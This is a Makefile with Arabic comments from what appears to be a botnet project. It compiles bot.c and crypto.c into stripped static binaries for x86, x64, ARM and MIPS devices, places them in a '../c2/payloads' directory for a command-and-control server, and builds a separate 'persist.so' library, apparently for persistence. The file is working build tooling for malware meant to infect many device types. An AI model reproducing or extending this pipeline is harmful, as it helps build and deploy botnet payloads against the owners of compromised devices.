CC=gcc
CFLAGS=-Os -s -static -pthread -Wall -Wextra -Wno-unused-parameter \
  -fno-asynchronous-unwind-tables -fvisibility=hidden -fstack-protector-strong
SRC=bot.c crypto.c
SO=-Os -s -shared -fPIC -fvisibility=hidden -Wall
CROSS=arm-linux-gnueabi-gcc aarch64-linux-gnu-gcc mips-linux-gnu-gcc \
  mipsel-linux-gnu-gcc mips64-linux-gnuabi64-gcc

all: test bots so

# بوابة إلزامية: لا بناء إن فشل التوافق
test:
	$(CC) -O2 -o /tmp/ct crypto.c crypto_test.c && /tmp/ct

bots: test
	mkdir -p ../c2/payloads
	$(CC) $(CFLAGS) -DARCH_TAG=\"x86\" -o ../c2/payloads/x86 $(SRC)
	$(CC) $(CFLAGS) -DARCH_TAG=\"x64\" -o ../c2/payloads/x64 $(SRC)
	@for t in $(CROSS); do command -v $$t >/dev/null 2>&1 || echo "  [تخطي] $$t غير مثبّت"; done
	-@command -v arm-linux-gnueabi-gcc >/dev/null 2>&1 && $(CC_FORCE) arm-linux-gnueabi-gcc $(CFLAGS) -DARCH_TAG=\"arm\" -o ../c2/payloads/arm $(SRC) || true
	-@command -v arm-linux-gnueabi-gcc >/dev/null 2>&1 && arm-linux-gnueabi-gcc $(CFLAGS) -march=armv7-a -DARCH_TAG=\"arm7\" -o ../c2/payloads/arm7 $(SRC) || true
	-@command -v aarch64-linux-gnu-gcc >/dev/null 2>&1 && aarch64-linux-gnu-gcc $(CFLAGS) -DARCH_TAG=\"aarch64\" -o ../c2/payloads/aarch64 $(SRC) || true
	-@command -v mips-linux-gnu-gcc >/dev/null 2>&1 && mips-linux-gnu-gcc $(CFLAGS) -DARCH_TAG=\"mips\" -o ../c2/payloads/mips $(SRC) || true
	-@command -v mipsel-linux-gnu-gcc >/dev/null 2>&1 && mipsel-linux-gnu-gcc $(CFLAGS) -DARCH_TAG=\"mipsel\" -o ../c2/payloads/mipsel $(SRC) || true
	-@command -v mips64-linux-gnuabi64-gcc >/dev/null 2>&1 && mips64-linux-gnuabi64-gcc $(CFLAGS) -DARCH_TAG=\"mips64\" -o ../c2/payloads/mips64 $(SRC) || true
	@ls -1 ../c2/payloads | grep -v '^\.' | tr '\n' ' '; echo

so:
	$(CC) $(SO) -o ../c2/payloads/persist.so persist.so.c

clean:
	rm -f ../c2/payloads/*
